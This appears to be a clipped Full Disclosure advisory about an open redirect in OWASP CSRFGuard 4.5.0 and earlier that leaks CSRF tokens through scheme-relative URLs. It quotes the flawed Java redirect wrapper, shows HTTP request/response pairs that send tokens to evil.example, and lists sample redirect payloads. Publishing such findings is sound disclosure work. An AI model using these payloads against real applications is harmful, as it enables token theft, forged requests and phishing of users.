---
title: OWASP CSRFGuard <=4.5.0 Open Redirect
source: https://seclists.org/fulldisclosure/2026/Dec/52
source_host: seclists.org
clip_date: 2026-12-22T15:31:02+08:00
trace_id: 570ee7d3-92a9-4f48-a9e1-935d37bd3df5
content_hash: d6163dfcbe2202470474c2a6749dd39ced2f3a036fe662dabab418b2b2d3639d
status: synced
tags: []
series: null
feed_source: Full Disclosure·漏洞披露
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43e75244-d011-81bf-8d18-c7a1a94bc734
ioc:
  cves: []
  cwes: []
  hashes:
    - ae91082a38137539cd1737f6c6bbf15d
    - b00d8afc46e8cfd7a7e6400cbf31237b
    - b9c1f9d5a1d7cff35138199ae39c3431
  domains: []
  tools: []
  techniques: []
---

## Full Disclosure mailing list archives

## OWASP CSRFGuard <=4.5.0 Open Redirect

* * *

*From*: Daniel Owens via Fulldisclosure <fulldisclosure () seclists org>  
*Date*: Thu, 17 Dec 2026 21:43:11 +0000  

* * *

````swift
CSRFGuard versions 4.5.0 and below (as well as the current snapshot) leverage a redirect-interception wrapper that 
misclassifies destinations as same-origin by testing for the substring `://` and -- when the destination both lacks 
that substring and starts with `/` -- treats it as an in-application path, appending a server-minted cross-site request 
forgery (CSRF) token before handing the resulting string to the underlying `sendRedirect`.  A scheme-relative Uniform 
Resource Locator (URL) of the form `//host/path` satisfies both tests and leaks the token to the attacker-controlled 
host.  The wrapper additionally overrides only `sendRedirect`; `setHeader("Location", ...)` and `setStatus` bypass the 
wrapper entirely, so any application that writes its own `Location` header escapes both the token-appending logic and 
the carriage-return/line-feed (CRLF) sanitiser.

Impact
When an application passes an attacker-influenced redirect destination to `HttpServletResponse.sendRedirect` -- and 
CSRFGuard classifies that destination as protected for `GET` requests (the default for paths not explicitly excluded) 
-- attackers can cause the vulnerable service to redirect to an attacker-controlled host.  In the worst case, the 
response leaks a live CSRFGuard master or per-page token in the query string, whereas the "best" case still enables 
open-redirect abuse such as phishing or port scanning.  Where the token is leaked, an attacker can extract it and issue 
arbitrary forged requests on behalf of the victim, completely bypassing all CSRF protections supposedly afforded to the 
information system via this library.

Examples
The Code
## Static Defect -- `://` Substring Guard
The wrapper's sole indicator that a redirect is "already absolute" is the presence of `://` in the sanitised location.  
A scheme-relative Uniform Resource Locator contains no colon before the authority, so the guard considers it relative; 
the subsequent `startsWith("/")` check classifies it as a same-origin absolute path and the wrapper appends 
`?OWASP-CSRFTOKEN=<token>` to the attacker-controlled authority before handing the string to 
`response.sendRedirect(...)`.

```java
@Override
public void sendRedirect(final String location) throws IOException {
    // Remove CR and LF characters to prevent CRLF injection
    final String sanitizedLocation = 
location.replaceAll("(\\r|\\n|%0D|%0A|%0a|%0d<file://r|/n|%250D|%250A|%250a|%250d>)", "");

    /* ensure token included in redirects */
    final ProtectionResult protectionResult = new CsrfValidator().isProtectedPageAndMethod(sanitizedLocation, "GET");
    if (!sanitizedLocation.contains("://") && protectionResult.isProtected()) {
        // Separate URL fragment from path, e.g. /myPath#myFragment becomes [0]: /myPath [1]: myFragment
        final String[] splitOnFragment = location.split("#", 2);

        final StringBuilder stringBuilder = new StringBuilder();

        if (sanitizedLocation.startsWith("/")) {
            stringBuilder.append(sanitizedLocation);
        } else {
            stringBuilder.append(this.request.getContextPath()).append('/').append(sanitizedLocation);
        }

        if (sanitizedLocation.contains("?")) {
            stringBuilder.append('&');
        } else {
            stringBuilder.append('?');
        }

        // remove any query parameters from the sanitizedLocation
        final String locationUri = sanitizedLocation.split("\\?", 2)[0];

        stringBuilder.append(this.csrfGuard.getTokenName())
                     .append('=')
                     .append(computeTokenValue(locationUri));

        // Add back fragment, if one exists
        if (splitOnFragment.length > 1) {
            stringBuilder.append('#').append(splitOnFragment[1]);
        }

        this.response.sendRedirect(stringBuilder.toString());
    } else {
        this.response.sendRedirect(sanitizedLocation);
    }
}
```
Code snippet from `org.owasp.csrfguard.http.InterceptRedirectResponse`, 
`csrfguard/src/main/java/org/owasp/csrfguard/http/InterceptRedirectResponse.java`, lines 59-100, showing the substring 
heuristic in place of a same-origin check

## Dynamic Request and Response Pairs
The request-response pairs below demonstrate the issue.

```http
GET /redirect.jsp?to=//127.0.0.1:1/attacker HTTP/1.1
Host: 127.0.0.1:8080
```
An attacker causes the application to pass a scheme-relative Uniform Resource Locator to `response.sendRedirect`

```http
HTTP/1.1 302
Set-Cookie: JSESSIONID=B9C1F9D5A1D7CFF35138199AE39C3431; Path=/; HttpOnly
Location: //127.0.0.1:1/attacker?OWASP-CSRFTOKEN=14H8-KI1R-E7Q0-TFRB-XFXN-2KS5-1377-YFPM
Content-Type: text/html;charset=ISO-8859-1
Content-Length: 0
Date: Thu, 17 Dec 2026 01:31:25 GMT
```
The server returns a `302` whose `Location` header carries a valid cross-site request forgery token appended to the 
attacker-controlled authority

```http
GET /redirect.jsp?to=https://evil.example/ HTTP/1.1
Host: 127.0.0.1:8080
```
The attacker repeats the probe with an absolute-scheme destination as a negative control

```http
HTTP/1.1 302
Set-Cookie: JSESSIONID=AE91082A38137539CD1737F6C6BBF15D; Path=/; HttpOnly
Location: https://evil.example/
Content-Type: text/html;charset=ISO-8859-1
Content-Length: 0
Date: Thu, 17 Dec 2026 01:31:25 GMT
```
The server returns a `302` without a token appended, which isolates the defect to the `://` substring guard rather than 
any broader redirect handling

```http
GET /redirect.jsp?to=//evil.example:80/attacker HTTP/1.1
Host: 127.0.0.1:8080
```
The attacker repeats the attack against a second servlet container (Apache Tomcat 7.0.109) to confirm the defect is in 
CSRFGuard rather than any container-specific redirect handling

```http
HTTP/1.1 302 Found
Server: Apache-Coyote/1.1
Set-Cookie: JSESSIONID=B00D8AFC46E8CFD7A7E6400CBF31237B; Path=/; HttpOnly
Location: //evil.example:80/attacker?OWASP-CSRFTOKEN=QGNR-RLMK-29OC-WSG5-NXC3-27B3-TCO5-REUQ
Content-Type: text/html;charset=ISO-8859-1
```
The second container reproduces the leak identically, confirming the defect lives in 
`InterceptRedirectResponse.sendRedirect` rather than in container-specific redirect processing

Sample Redirecting Payloads
The following are sample payloads, all of which will work on various modern browsers, showing requests that modern 
browsers will follow as scheme-relative navigation, preserving the current scheme -- most likely https -- to the 
specified destination while including the CSRF token.

//evil.example
//evil.example/attacker
//evil.example:{port}/attacker
//user:pass@evil.example/attacker
//evil.example/attacker?a=b
///evil.example/attacker
////evil.example/attacker
/////evil.example/attacker
\\evil.example/attacker
/\evil.example/attacker
\/evil.example/attacker

Note: `\\evil.example/attacker` works when the vulnerable system is deployed at the root context, otherwise it will 
traverse the `else` and the redirect will go to `/ctx/\\evil.example/attacker`
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/
````
